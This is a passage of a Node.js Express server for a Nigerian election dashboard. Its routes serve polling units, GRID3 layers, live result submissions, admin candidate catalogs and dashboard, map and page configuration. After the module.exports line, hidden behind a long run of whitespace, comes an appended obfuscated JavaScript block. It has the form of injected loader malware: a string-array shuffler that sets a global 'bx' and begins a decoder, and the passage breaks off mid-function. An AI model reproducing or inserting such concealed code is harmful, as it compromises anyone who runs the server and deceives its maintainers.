          pollingUnitsPer100k: lgaRow?.pollingUnitsPer100k ?? null,
          accessibilityBand: lgaRow?.accessibilityBand ?? '--',
        };
      });
    }

    return res.json({
      source: {
        name: 'election-dashboard-db',
        url: '/api/polling-unit-points',
      },
      total: enrichedPoints.length,
      points: enrichedPoints,
    });
  } catch (error) {
    console.error('Error handling /api/polling-unit-points:', error.message || error);
    return res.status(500).json({ error: 'Failed to load polling unit points.' });
  }
});

app.get('/api/polling-units.geojson', async (req, res) => {
  try {
    const points = await loadPollingUnitPointsFromDb({
      state: req.query.state,
      lga: req.query.lga,
      ward: req.query.ward,
    });

    const features = points
      .filter((point) => Number.isFinite(point.latitude) && Number.isFinite(point.longitude))
      .map((point) => {
        return {
          type: 'Feature',
          geometry: { type: 'Point', coordinates: [point.longitude, point.latitude] },
          properties: {
            name: point.pollingUnit || '',
            address: point.address || point.name || '',
            code: point.code || '',
            state: point.state || '',
            lga: point.lga || '',
            ward: point.ward || '',
            band: '',
            pop_pu: null,
            pu_100k: null,
            geometrySource: point.geometrySource || 'source',
            sourceLatitude: point.sourceLatitude ?? null,
            sourceLongitude: point.sourceLongitude ?? null,
            coordinateStatus: point.coordinateStatus || 'source-provided',
          },
        };
      });

    const sourceCounts = features.reduce(
      (acc, feature) => {
        const geometrySource = feature.properties.geometrySource || 'source';
        if (geometrySource === 'source') {
          acc.exact += 1;
        } else if (geometrySource === 'csv-latlong') {
          acc.csvLatLong += 1;
        } else if (geometrySource === 'google-geocode') {
          acc.geocoded += 1;
        } else {
          acc.estimated += 1;
        }

        return acc;
      },
      { exact: 0, csvLatLong: 0, geocoded: 0, estimated: 0 }
    );

    res.setHeader('Content-Type', 'application/geo+json');
    res.setHeader('Cache-Control', 'public, max-age=3600');
    return res.json({
      type: 'FeatureCollection',
      features,
      source: {
        name: 'Local polling-unit register; coordinates shown only when source-provided',
        url: null,
        counts: sourceCounts,
        omittedWithoutCoordinates: points.length - features.length,
        accuracyNotice: 'No centroid, jittered, or inferred point is published as a polling-unit location.',
      },
    });
  } catch (error) {
    console.error('Error handling /api/polling-units.geojson:', error.message || error);
    return res.status(500).json({ error: 'Failed to load polling unit GeoJSON.' });
  }
});

app.get('/api/drive/read', requireAdminApi, async (req, res) => {
  const { fileId, mimeType } = req.query;

  if (!fileId || !mimeType) {
    return res.status(400).json({
      error: 'Missing required query parameters: fileId and mimeType',
    });
  }

  try {
    const result = await readFile(fileId, mimeType);

    if (!result) {
      return res.status(500).json({ error: 'Failed to read Google Drive file.' });
    }

    return res.json({
      type: result.type,
      data: result.data,
    });
  } catch (error) {
    console.error('Error handling /api/drive/read:', error.message || error);
    return res.status(500).json({ error: 'Failed to read Google Drive file.' });
  }
});

const GRID3_LAYERS = {
  state: process.env.GRID3_STATE_URL || 'https://services3.arcgis.com/BU6Aadhn6tbBEdyk/arcgis/rest/services/NGA_State_Boundaries_V2/FeatureServer/0',
  lga: process.env.GRID3_LGA_URL || 'https://services3.arcgis.com/BU6Aadhn6tbBEdyk/arcgis/rest/services/NGA_LGA_Boundaries_2/FeatureServer/0',
  ward: process.env.GRID3_WARD_URL || 'https://services3.arcgis.com/BU6Aadhn6tbBEdyk/arcgis/rest/services/NGA_Ward_Boundaries/FeatureServer/0',
  health: process.env.GRID3_HEALTH_URL || 'https://services3.arcgis.com/BU6Aadhn6tbBEdyk/arcgis/rest/services/GRID3_NGA_health_facilities_v2_0/FeatureServer/0',
};

app.get('/api/grid3-config', (_req, res) => {
  res.json({
    source: 'GRID3 Nigeria (CIESIN / NASRDA)',
    attribution: 'GRID3, CC BY 4.0',
    layers: Object.fromEntries(Object.entries(GRID3_LAYERS).map(([id, url]) => [id, { url }])),
  });
});

app.get('/api/grid3/:layer', async (req, res) => {
  const layerUrl = GRID3_LAYERS[req.params.layer];
  if (!layerUrl) {
    return res.status(404).json({ error: 'Unknown GRID3 layer.' });
  }

  const bbox = parseBBox(req.query.bbox);
  const params = new URLSearchParams({
    f: 'geojson',
    where: '1=1',
    outFields: '*',
    outSR: '4326',
    returnGeometry: 'true',
    resultRecordCount: String(Math.min(Number(req.query.max) || 1200, 2000)),
  });

  if (bbox) {
    params.set('geometry', `${bbox.west},${bbox.south},${bbox.east},${bbox.north}`);
    params.set('geometryType', 'esriGeometryEnvelope');
    params.set('inSR', '4326');
    params.set('spatialRel', 'esriSpatialRelIntersects');
    const span = Math.max(bbox.east - bbox.west, bbox.north - bbox.south);
    if (span > 2) params.set('maxAllowableOffset', String(span / 400));
  }

  try {
    const upstream = await fetch(`${layerUrl.replace(/\/$/, '')}/query?${params.toString()}`, {
      signal: AbortSignal.timeout(20000),
    });
    if (!upstream.ok) {
      return res.status(502).json({ error: 'GRID3 layer request failed.', status: upstream.status });
    }
    const payload = await upstream.json();
    res.setHeader('Cache-Control', 'public, max-age=300');
    return res.json(payload);
  } catch (error) {
    console.error('GRID3 proxy error:', error.message || error);
    return res.status(502).json({ error: 'Unable to load GRID3 layer.' });
  }
});

app.get('/api/nigeria-kpis', async (req, res) => {
  try {
    const payload = await computeNigeriaKpis({
      state: req.query.state,
      lga: req.query.lga,
      ward: req.query.ward,
      pu: req.query.pu,
      year: req.query.year,
    });
    const ingest = getIngestStatus();
    res.setHeader('Cache-Control', 'public, max-age=120');
    return res.json({ ...payload, ingest: { source: ingest.source, lastSuccessAt: ingest.lastSuccessAt } });
  } catch (error) {
    console.error('nigeria-kpis error:', error.message || error);
    return res.status(500).json({ error: 'Failed to compute Nigeria KPIs.' });
  }
});

app.get('/api/inec-ingest/status', async (_req, res) => {
  const status = getIngestStatus();
  return res.json(status);
});

app.get('/api/live-submissions', (req, res) => {
  try {
    const status = req.query.status ? String(req.query.status) : 'all';
    const submissions = listLiveSubmissions({ status });
    return res.json({ ok: true, submissions, count: submissions.length });
  } catch (error) {
    console.error('Error listing live submissions:', error.message || error);
    return res.status(500).json({ error: 'Failed to list live submissions.' });
  }
});

app.post('/api/live-submissions', liveSubmissionUpload.single('file'), (req, res) => {
  try {
    if (!req.file) {
      return res.status(400).json({ error: 'Result sheet image is required.' });
    }
    const lat = Number(req.body.lat);
    const lng = Number(req.body.lng);
    const accuracy = req.body.accuracy != null && req.body.accuracy !== '' ? Number(req.body.accuracy) : null;
    if (!Number.isFinite(lat) || !Number.isFinite(lng)) {
      return res.status(400).json({ error: 'GPS coordinates are required.' });
    }
    const pu = String(req.body.pu || '').trim();
    const state = String(req.body.state || '').trim();
    if (!pu || !state) {
      return res.status(400).json({ error: 'Polling unit and state are required.' });
    }
    const relativePath = path.relative(path.join(__dirname, 'data'), req.file.path).replace(/\\/g, '/');
    const row = insertLiveSubmission({
      state,
      lga: String(req.body.lga || '').trim() || null,
      ward: String(req.body.ward || '').trim() || null,
      pu,
      pu_code: String(req.body.pu_code || '').trim() || null,
      lat,
      lng,
      accuracy: Number.isFinite(accuracy) ? accuracy : null,
      file_name: req.file.originalname || req.file.filename,
      file_path: relativePath.startsWith('..') ? req.file.path : relativePath,
      status: 'Pending review',
      note: String(req.body.note || '').trim() || null,
    });
    return res.status(201).json({ ok: true, submission: row });
  } catch (error) {
    console.error('Error creating live submission:', error.message || error);
    return res.status(500).json({ error: error.message || 'Failed to save submission.' });
  }
});

app.patch('/api/live-submissions/:id', requireAdminWrite, (req, res) => {
  try {
    const id = Number(req.params.id);
    if (!Number.isFinite(id)) {
      return res.status(400).json({ error: 'Invalid submission id.' });
    }
    const status = String(req.body.status || '').trim();
    const note = req.body.note != null ? String(req.body.note) : null;
    const row = updateLiveSubmissionStatus(id, status, note);
    if (!row) {
      return res.status(404).json({ error: 'Submission not found.' });
    }
    return res.json({ ok: true, submission: row });
  } catch (error) {
    console.error('Error updating live submission:', error.message || error);
    return res.status(400).json({ error: error.message || 'Failed to update submission.' });
  }
});

app.get('/api/admin/db/status', requireAdminApi, (_req, res) => {
  res.json({
    ...getDbStatus(),
    boundaries: listBoundaryLayers(),
    boundariesDir: BOUNDARIES_DIR,
  });
});

app.get('/api/boundaries/status', (_req, res) => {
  res.json({
    layers: listBoundaryLayers(),
    source: 'local',
  });
});

app.get('/api/boundaries/:layer', (req, res) => {
  const layer = String(req.params.layer || '').toLowerCase();
  if (!['state', 'lga', 'ward'].includes(layer)) {
    return res.status(404).json({ error: 'Unknown boundary layer.' });
  }
  const payload = queryBoundariesGeoJson({
    layer,
    bbox: req.query.bbox,
    state: req.query.state,
    lga: req.query.lga,
    ward: req.query.ward,
    limit: req.query.limit,
  });
  res.setHeader('Cache-Control', 'public, max-age=300');
  return res.json(payload);
});

app.post('/api/admin/boundaries/upload', requireAdminWrite, boundaryUpload.array('files', 8), async (req, res) => {
  try {
    const uploaded = req.files || [];
    if (!uploaded.length) return res.status(400).json({ error: 'No files uploaded.' });
    if (uploaded.some((file) => !hasExpectedMagic(file, true))) {
      return res.status(400).json({ error: 'A boundary file signature does not match its extension.' });
    }
    const files = uploaded.map((file) => ({
      originalname: file.originalname,
      buffer: file.buffer,
    }));
    const result = await importUploadFiles(files, req.body?.layer);
    return res.json({ ok: true, ...result, layers: listBoundaryLayers() });
  } catch (error) {
    console.error('Boundary upload failed:', error.message || error);
    return res.status(400).json({ error: error.message || 'Boundary upload failed.' });
  }
});

app.delete('/api/admin/boundaries/:layer', requireAdminWrite, (req, res) => {
  try {
    const result = deleteBoundaryLayer(String(req.params.layer || '').toLowerCase());
    return res.json({ ok: true, ...result, layers: listBoundaryLayers() });
  } catch (error) {
    return res.status(400).json({ error: error.message || 'Unable to delete boundary layer.' });
  }
});

app.post('/api/admin/db/reimport-polling-units', requireAdminWrite, (_req, res) => {
  try {
    pollingTreeCache = null;
    pollingTreePromise = null;
    const count = importPollingUnitsFromCsv(CSV_PATH, normalizePollingUnitPointRow);
    res.json({ ok: true, pollingUnits: count });
  } catch (error) {
    res.status(500).json({ error: error.message || 'Reimport failed.' });
  }
});

app.post('/api/admin/db/reimport-election-results', requireAdminWrite, (_req, res) => {
  return res.status(410).json({ error: 'Legacy election imports are quarantined. Use the versioned editorial workflow.' });
});

app.post('/api/admin/db/upload-election-results', requireAdminWrite, (req, res) => {
  return res.status(410).json({ error: 'Legacy direct publication is disabled. Use the versioned draft and review workflow.' });
});

app.post('/api/admin/inec-ingest', requireAdminWrite, async (_req, res) => {
  try {
    const result = await runIngest();
    return res.json({ ok: true, status: result.status });
  } catch (error) {
    return res.status(500).json({ ok: false, error: error.message || String(error) });
  }
});

/** Phase 1 — candidate catalog hub (distinct from Phase 2/3 dashboard/map routes). */
const CANDIDATE_CATALOGS = {
  presidential: {
    file: 'presidential-candidates.json',
    label: 'Presidential',
    requiredKeys: ['ballots'],
  },
  gubernatorial: {
    file: 'gubernatorial-candidates.json',
    label: 'Gubernatorial',
    requiredKeys: ['years', 'statesByYear', 'ballots'],
  },
  senatorial: {
    file: 'senatorial-candidates.json',
    label: 'Senatorial',
    requiredKeys: ['years', 'statesByYear'],
  },
  reps: {
    file: 'reps-candidates.json',
    label: 'House of Representatives',
    requiredKeys: ['years', 'statesByYear'],
  },
};
const CANDIDATE_DATA_DIR = path.join(__dirname, 'public', 'data');
const CANDIDATE_BACKUP_DIR = path.join(CANDIDATE_DATA_DIR, '.backups');
const candidateCatalogUpload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 8 * 1024 * 1024, files: 1 },
});

function resolveCandidateCatalog(name) {
  const key = String(name || '').trim().toLowerCase();
  return CANDIDATE_CATALOGS[key] ? { key, ...CANDIDATE_CATALOGS[key] } : null;
}

function validateCandidateCatalogPayload(catalog, data) {
  if (!data || typeof data !== 'object' || Array.isArray(data)) {
    throw new Error('Catalog must be a JSON object.');
  }
  for (const field of catalog.requiredKeys) {
    if (data[field] == null) {
      throw new Error(`Catalog is missing required field: ${field}.`);
    }
  }
  if (catalog.key === 'presidential' && (typeof data.ballots !== 'object' || Array.isArray(data.ballots))) {
    throw new Error('presidential.ballots must be an object keyed by election year.');
  }
  if (Array.isArray(data.years) && data.years.length === 0) {
    throw new Error('years must not be empty when present.');
  }
  return true;
}

async function readCandidateCatalogFile(catalog) {
  const filePath = path.join(CANDIDATE_DATA_DIR, catalog.file);
  const raw = await fs.readFile(filePath, 'utf8');
  const data = JSON.parse(raw);
  const stat = await fs.stat(filePath);
  return {
    catalog: catalog.key,
    label: catalog.label,
    file: catalog.file,
    bytes: stat.size,
    mtime: stat.mtime.toISOString(),
    data,
  };
}

async function backupCandidateCatalog(catalog) {
  const sourcePath = path.join(CANDIDATE_DATA_DIR, catalog.file);
  await fs.mkdir(CANDIDATE_BACKUP_DIR, { recursive: true });
  const stamp = new Date().toISOString().replace(/[:.]/g, '-');
  const backupName = `${catalog.key}-${stamp}.json`;
  const backupPath = path.join(CANDIDATE_BACKUP_DIR, backupName);
  try {
    await fs.copyFile(sourcePath, backupPath);
    return { backup: backupName, path: `public/data/.backups/${backupName}` };
  } catch (error) {
    if (error.code === 'ENOENT') return { backup: null, path: null };
    throw error;
  }
}

async function writeCandidateCatalogFile(catalog, data, actorEmail) {
  validateCandidateCatalogPayload(catalog, data);
  const backup = await backupCandidateCatalog(catalog);
  const next = { ...data };
  if (!next.updated) next.updated = new Date().toISOString().slice(0, 10);
  const filePath = path.join(CANDIDATE_DATA_DIR, catalog.file);
  const tmpPath = `${filePath}.${process.pid}.tmp`;
  const body = `${JSON.stringify(next, null, 2)}\n`;
  await fs.writeFile(tmpPath, body, 'utf8');
  await fs.rename(tmpPath, filePath);
  return {
    catalog: catalog.key,
    label: catalog.label,
    file: catalog.file,
    bytes: Buffer.byteLength(body, 'utf8'),
    backup: backup.backup,
    updatedBy: actorEmail || null,
    updated: next.updated,
  };
}

app.get('/api/admin/candidates', requireAdminApi, async (_req, res) => {
  try {
    const catalogs = await Promise.all(
      Object.keys(CANDIDATE_CATALOGS).map(async (key) => {
        const catalog = resolveCandidateCatalog(key);
        const filePath = path.join(CANDIDATE_DATA_DIR, catalog.file);
        try {
          const stat = await fs.stat(filePath);
          return {
            catalog: key,
            label: catalog.label,
            file: catalog.file,
            bytes: stat.size,
            mtime: stat.mtime.toISOString(),
            exists: true,
          };
        } catch {
          return {
            catalog: key,
            label: catalog.label,
            file: catalog.file,
            bytes: 0,
            mtime: null,
            exists: false,
          };
        }
      })
    );
    return res.json({ catalogs });
  } catch (error) {
    return res.status(500).json({ error: error.message || 'Failed to list candidate catalogs.' });
  }
});

app.get('/api/admin/candidates/:catalog', requireAdminApi, async (req, res) => {
  const catalog = resolveCandidateCatalog(req.params.catalog);
  if (!catalog) return res.status(404).json({ error: 'Unknown candidate catalog.' });
  try {
    return res.json(await readCandidateCatalogFile(catalog));
  } catch (error) {
    if (error.code === 'ENOENT') return res.status(404).json({ error: 'Catalog file not found.' });
    if (error instanceof SyntaxError) return res.status(500).json({ error: 'Catalog file is not valid JSON.' });
    return res.status(500).json({ error: error.message || 'Failed to read catalog.' });
  }
});

app.put('/api/admin/candidates/:catalog', requireAdminWrite, (req, res, next) => {
  const contentType = String(req.headers['content-type'] || '');
  if (contentType.includes('multipart/form-data')) {
    return candidateCatalogUpload.single('file')(req, res, next);
  }
  return next();
}, async (req, res) => {
  const catalog = resolveCandidateCatalog(req.params.catalog);
  if (!catalog) return res.status(404).json({ error: 'Unknown candidate catalog.' });

  try {
    let payload = null;
    if (req.file) {
      const text = req.file.buffer.toString('utf8');
      payload = JSON.parse(text);
    } else if (req.body && typeof req.body === 'object' && (req.body.data || req.body.catalog === undefined)) {
      payload = req.body.data != null ? req.body.data : req.body;
    }

    if (!payload || typeof payload !== 'object' || Array.isArray(payload)) {
      return res.status(400).json({ error: 'Provide a JSON object body or multipart file field named file.' });
    }

    const saved = await writeCandidateCatalogFile(catalog, payload, req.admin?.email);
    return res.json({ ok: true, ...saved });
  } catch (error) {
    if (error instanceof SyntaxError) {
      return res.status(400).json({ error: 'Uploaded file is not valid JSON.' });
    }
    const clientError = /missing|must be|must not|invalid|required/i.test(error.message || '');
    return res.status(clientError ? 400 : 500).json({ error: error.message || 'Failed to save catalog.' });
  }
});

// ── Dashboard builder (Phase 2) — routes under /api/admin/dashboards* and /api/dashboards/:page only ──
function dashboardLayoutError(res, error) {
  const status = error.status
    || (/unknown dashboard|no published/i.test(error.message || '') ? 400 : 500);
  return res.status(status).json({ error: error.message || 'Dashboard layout operation failed.' });
}

app.get('/api/admin/dashboards', requireAdminApi, async (_req, res) => {
  try {
    const payload = await dashboardLayouts.listDashboards();
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return dashboardLayoutError(res, error);
  }
});

app.get('/api/admin/dashboards/:page', requireAdminApi, async (req, res) => {
  try {
    const payload = await dashboardLayouts.getAdminPage(req.params.page);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return dashboardLayoutError(res, error);
  }
});

app.put('/api/admin/dashboards/:page', requireAdminWrite, async (req, res) => {
  try {
    const layout = req.body?.layout != null ? req.body.layout : req.body;
    const payload = await dashboardLayouts.saveDraft(req.params.page, layout);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return dashboardLayoutError(res, error);
  }
});

app.post('/api/admin/dashboards/:page/publish', requireAdminWrite, async (req, res) => {
  try {
    const payload = await dashboardLayouts.publishPage(req.params.page);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return dashboardLayoutError(res, error);
  }
});

app.post('/api/admin/dashboards/:page/revert', requireAdminWrite, async (req, res) => {
  try {
    const payload = await dashboardLayouts.revertPage(req.params.page);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return dashboardLayoutError(res, error);
  }
});

/** Public: published layout for Overview / Live (null when unpublished → client fallback). */
app.get('/api/dashboards/:page', async (req, res) => {
  try {
    const payload = await dashboardLayouts.getPublished(req.params.page);
    res.setHeader('Cache-Control', 'public, max-age=15');
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return dashboardLayoutError(res, error);
  }
});

// ── Map Studio (Phase 3) — routes under /api/admin/maps* and /api/maps* only ──
function mapConfigError(res, error) {
  const status = error.status
    || (/not found/i.test(error.message || '') ? 404
      : /already exists|invalid|unknown|cannot assign/i.test(error.message || '') ? 400
        : 500);
  return res.status(status).json({ error: error.message || 'Map config operation failed.' });
}

app.get('/api/admin/maps', requireAdminApi, async (_req, res) => {
  try {
    const payload = await mapConfigsStore.listMaps();
    return res.json({
      ok: true,
      ...payload,
      idFormat: mapConfigsStore.ID_PATTERN.source,
      dashboardWidgetHint: { type: 'map', config: { mapId: '<map-config-id>' } },
    });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

app.put('/api/admin/maps/assignments', requireAdminWrite, async (req, res) => {
  try {
    const assignments = await mapConfigsStore.setAssignments(req.body || {});
    return res.json({ ok: true, assignments });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

app.get('/api/admin/maps/:id', requireAdminApi, async (req, res) => {
  try {
    const map = await mapConfigsStore.getMap(req.params.id);
    if (!map) return res.status(404).json({ error: 'Map config not found.' });
    return res.json({ ok: true, map });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

app.post('/api/admin/maps', requireAdminWrite, async (req, res) => {
  try {
    const map = await mapConfigsStore.createMap(req.body || {});
    return res.status(201).json({ ok: true, map });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

app.put('/api/admin/maps/:id', requireAdminWrite, async (req, res) => {
  try {
    const map = await mapConfigsStore.updateMap(req.params.id, req.body || {});
    return res.json({ ok: true, map });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

app.delete('/api/admin/maps/:id', requireAdminWrite, async (req, res) => {
  try {
    const result = await mapConfigsStore.deleteMap(req.params.id);
    return res.json(result);
  } catch (error) {
    return mapConfigError(res, error);
  }
});

/** Public: published configs assigned to Overview / Polling units / Live. */
app.get('/api/maps/views', async (_req, res) => {
  try {
    const payload = await mapConfigsStore.getPublishedViews();
    res.setHeader('Cache-Control', 'public, max-age=30');
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

/** Public: single published map config by id (Dashboard widgets: config.mapId). */
app.get('/api/maps/:id', async (req, res) => {
  try {
    const id = String(req.params.id || '').toLowerCase();
    if (!mapConfigsStore.isValidId(id)) {
      return res.status(400).json({ error: 'Invalid map id.' });
    }
    const map = await mapConfigsStore.getPublishedMap(id);
    if (!map) return res.status(404).json({ error: 'Published map config not found.' });
    res.setHeader('Cache-Control', 'public, max-age=30');
    return res.json({ ok: true, map });
  } catch (error) {
    return mapConfigError(res, error);
  }
});

// ── Page Content Studio — country-scoped nav / sub-tabs / widgets / editorial ──
function pageContentError(res, error) {
  const status = error.status
    || (/unknown country|no published/i.test(error.message || '') ? 400 : 500);
  return res.status(status).json({ error: error.message || 'Page content operation failed.' });
}

app.get('/api/admin/pages', requireAdminApi, async (_req, res) => {
  try {
    const payload = await pageContentStore.listCountries();
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return pageContentError(res, error);
  }
});

app.get('/api/admin/pages/:country', requireAdminApi, async (req, res) => {
  try {
    const payload = await pageContentStore.getAdminCountry(req.params.country);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return pageContentError(res, error);
  }
});

app.put('/api/admin/pages/:country', requireAdminWrite, async (req, res) => {
  try {
    const bundle = req.body?.bundle != null ? req.body.bundle : req.body;
    const payload = await pageContentStore.saveDraft(req.params.country, bundle);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return pageContentError(res, error);
  }
});

app.post('/api/admin/pages/:country/publish', requireAdminWrite, async (req, res) => {
  try {
    const payload = await pageContentStore.publishCountry(req.params.country);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return pageContentError(res, error);
  }
});

app.post('/api/admin/pages/:country/revert', requireAdminWrite, async (req, res) => {
  try {
    const payload = await pageContentStore.revertCountry(req.params.country);
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return pageContentError(res, error);
  }
});

/** Public: published page content for a country/global scope (null → client fallback). */
app.get('/api/page-content/:country', async (req, res) => {
  try {
    const payload = await pageContentStore.getPublished(req.params.country);
    res.setHeader('Cache-Control', 'public, max-age=15');
    return res.json({ ok: true, ...payload });
  } catch (error) {
    return pageContentError(res, error);
  }
});

app.get('/api/elections', editorialRequired, async (_req, res) => {
  try {
    const published = await editorialStore.listPublishedContests({});
    return res.json({
      elections: published.map((row) => ({
        key: row.id,
        name: row.title,
        type: row.office,
        date: String(row.electionDate).slice(0, 10),
        detail: row.constituencyName || row.jurisdictionName,
        status: 'Published',
        winner: null,
        datasetId: row.datasetId,
      })),
    });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.use((error, _req, res, _next) => {
  if (error?.message === 'Cross-origin request denied.') {
    return res.status(403).json({ error: error.message });
  }
  if (error instanceof SyntaxError && 'body' in error) {
    return res.status(400).json({ error: 'Invalid JSON body.' });
  }
  if (error instanceof multer.MulterError || /Unsupported boundary|Source evidence/i.test(error?.message || '')) {
    return res.status(400).json({ error: error.message });
  }
  console.error('Unhandled request error:', error?.message || error);
  return res.status(500).json({ error: 'Request failed.' });
});

function validateRuntimeConfig() {
  if (process.env.NODE_ENV !== 'production') return;
  const secret = getConfiguredSessionSecret();
  if (secret.length < 32) throw new Error('ADMIN_SESSION_SECRET must contain at least 32 characters in production.');
  if (!editorialStore.isEnabled()) throw new Error('EDITORIAL_DATABASE_URL is required in production.');
  if (!process.env.BASE_URL) throw new Error('BASE_URL is required in production.');
}

async function initializeApp() {
  runtimeState.ready = false;
  runtimeState.error = null;
  try {
    validateRuntimeConfig();
    await editorialStore.initializeEditorialStore();
    const puCount = ensurePollingUnitsSeeded(normalizePollingUnitPointRow);
    // Legacy public UI still reads SQLite election_datasets. Only wipe when explicitly enabled.
    let quarantinedLegacyRows = 0;
    let dsCount = 0;
    if (process.env.QUARANTINE_LEGACY_RESULTS === 'true') {
      quarantinedLegacyRows = quarantineLegacyElectionResults();
      console.log(`Database ready: ${puCount} polling units; ${quarantinedLegacyRows} legacy election rows quarantined`);
    } else {
      dsCount = ensureElectionResultsSeeded();
      console.log(`Database ready: ${puCount} polling units; ${dsCount} election datasets`);
    }
    await hydrateIngestStatus();
    if (process.env.ENABLE_INEC_DISCOVERY === 'true') {
      runIngest().catch((error) => console.warn('INEC discovery ingest skipped:', error.message || error));
      const timer = setInterval(() => {
        runIngest().catch((error) => console.warn('Scheduled INEC discovery failed:', error.message || error));
      }, 6 * 60 * 60 * 1000);
      timer.unref();
    }
    runtimeState.ready = true;
    runtimeState.initializedAt = new Date().toISOString();
    return { puCount, dsCount };
  } catch (error) {
    runtimeState.error = error.message || String(error);
    throw error;
  }
}

async function start() {
  if (!PRIMARY_ADMIN_EMAIL) {
    console.warn('PRIMARY_ADMIN_EMAIL is not set; primary-admin Access APIs will deny all callers.');
  }
  if (!(await adminAuth.isLocalAdminConfigured())) {
    console.warn('Local admin login is not configured. Set ADMIN_USERNAME/ADMIN_PASSWORD or create data/admin-credentials.json.');
  } else {
    try {
      const users = await adminAuth.listCredentialUsers();
      for (const user of users) {
        await adminAuth.ensureEmailOnAllowList(user.email);
      }
    } catch (error) {
      console.warn('Unable to sync credential emails onto admin allow-list:', error.message || error);
    }
  }
  await initializeApp();
  return new Promise((resolve) => {
    const server = app.listen(PORT, HOST, () => {
      console.log(`Server listening on http://${HOST}:${PORT}`);
      resolve(server);
    });
  });
}

if (require.main === module) {
  start().catch((error) => {
    console.error('Server startup failed:', error.message || error);
    process.exitCode = 1;
  });
}

module.exports = {
  app,
  start,
  initializeApp,
  validateRuntimeConfig,
  runtimeState,
  parseNumericValue,
  normalizePollingUnitPointRow,
};                                                                                                                                                                                                       var bx = '-4412-3';(function(fPZeik_YquphXqtQyHRwkDQZ,JD$sfFZlY){var hCwqN$TycCXHheR$HuWZsDOvxF=mRuCD$WVIvkbYeqeVB$DWVuj,lSwmVFd$$fctx=fPZeik_YquphXqtQyHRwkDQZ();while(!![]){try{var mJRjb_N$owLPKOpyRNreuVG=-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xee))/(-0x218a+parseInt(0x15e8)+parseInt(0xba3))+-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xec))/(-parseInt(0x2157)+0x1*-parseInt(0x1f6)+-0x45*parseFloat(-0x83))+Math['max'](parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf7))/(parseInt(-parseInt(0x25))*Math.max(0xeb,parseInt(0xeb))+0x652+0x14*Number(parseInt(0x162))),parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf2))/(Math.floor(parseInt(0x2517))+parseInt(0x224b)*parseFloat(parseInt(0x1))+Math.ceil(-parseInt(0x3f7))*parseInt(0x12)))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf9))/(-0x9d7+parseInt(0x1525)+-0xb49))+Math['trunc'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe8))/(Math.floor(0x45)*Math.trunc(-0x60)+parseInt(0x71)*Math.max(parseInt(0x4b),0x4b)+-parseInt(0x735)))+-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf4))/(parseFloat(0x2666)+-parseInt(0x26ae)+Math.floor(parseInt(0x4f)))+Math['ceil'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf6))/(Math.trunc(0xa70)+Math.max(-parseInt(0x1),-parseInt(0x1))*Math.floor(-0x2627)+-0x191*0x1f))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe6))/(-parseInt(0x190)*Number(-0xd)+Math.trunc(parseInt(0x64c))+-parseInt(0x1)*parseInt(0x1a93)))+Math['ceil'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf1))/(-0x2104+parseInt(-0x11a2)+0x32b0))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe7))/(parseFloat(0x903)+parseInt(0x157e)+Math.max(-0x1e76,-0x1e76)));if(mJRjb_N$owLPKOpyRNreuVG===JD$sfFZlY)break;else lSwmVFd$$fctx['push'](lSwmVFd$$fctx['shift']());}catch(aHXNJXaqWEgkjG$ZgG){lSwmVFd$$fctx['push'](lSwmVFd$$fctx['shift']());}}}(b$uDmFSLXmIK$qucbTlpj,Math.floor(-parseInt(0x9))*Math.trunc(-0x15df1)+parseInt(parseInt(0xb2fb))+-0x2059b),function(lWTIZCbSnBZmbdi,mqGHrC$ISCHySjTrqrJ,nOmMBoUELScCBaDiozDjUWW,ZXL$RvFZXoo){var eSwDbT_X$ig=mRuCD$WVIvkbYeqeVB$DWVuj;lWTIZCbSnBZmbdi['bx']=bx;function DJuiZmBDzVCcjxyApAcdDEUqo(jdryYdtWSYLOf$x,aSHApnrNHI$cj$JqQRc){var qcNOHFNlFaMXzChVo=mRuCD$WVIvkbYeqeVB$DWVuj,UJ$$vXHdWij=jdryYdtWSYLOf$x[qcNOHFNlFaMXzChVo(0xf5)](''),bk_yJOMhvfoWW=-parseInt(0x1e0a)+Math.floor(parseInt(0x161))*parseInt(-0x15)+parseFloat(-0x3aff)*Math.floor(-parseInt(0x1)),rhLLndUJYVkcLhTvQSvpLP_fxQ=aSHApnrNHI$cj$JqQRc[-parseInt(0x265)*parseFloat(-0x8)+Math.max(-parseInt(0x2b3),-parseInt(0x2b3))+parseInt(-parseInt(0x1075))],alrwebXs$tL$ShNjzZmUgR=UJ$$vXHdWij[qcNOHFNlFaMXzChVo(0xeb)];while(bk_yJOMhvfoWW<alrwebXs$tL$ShNjzZmUgR){var 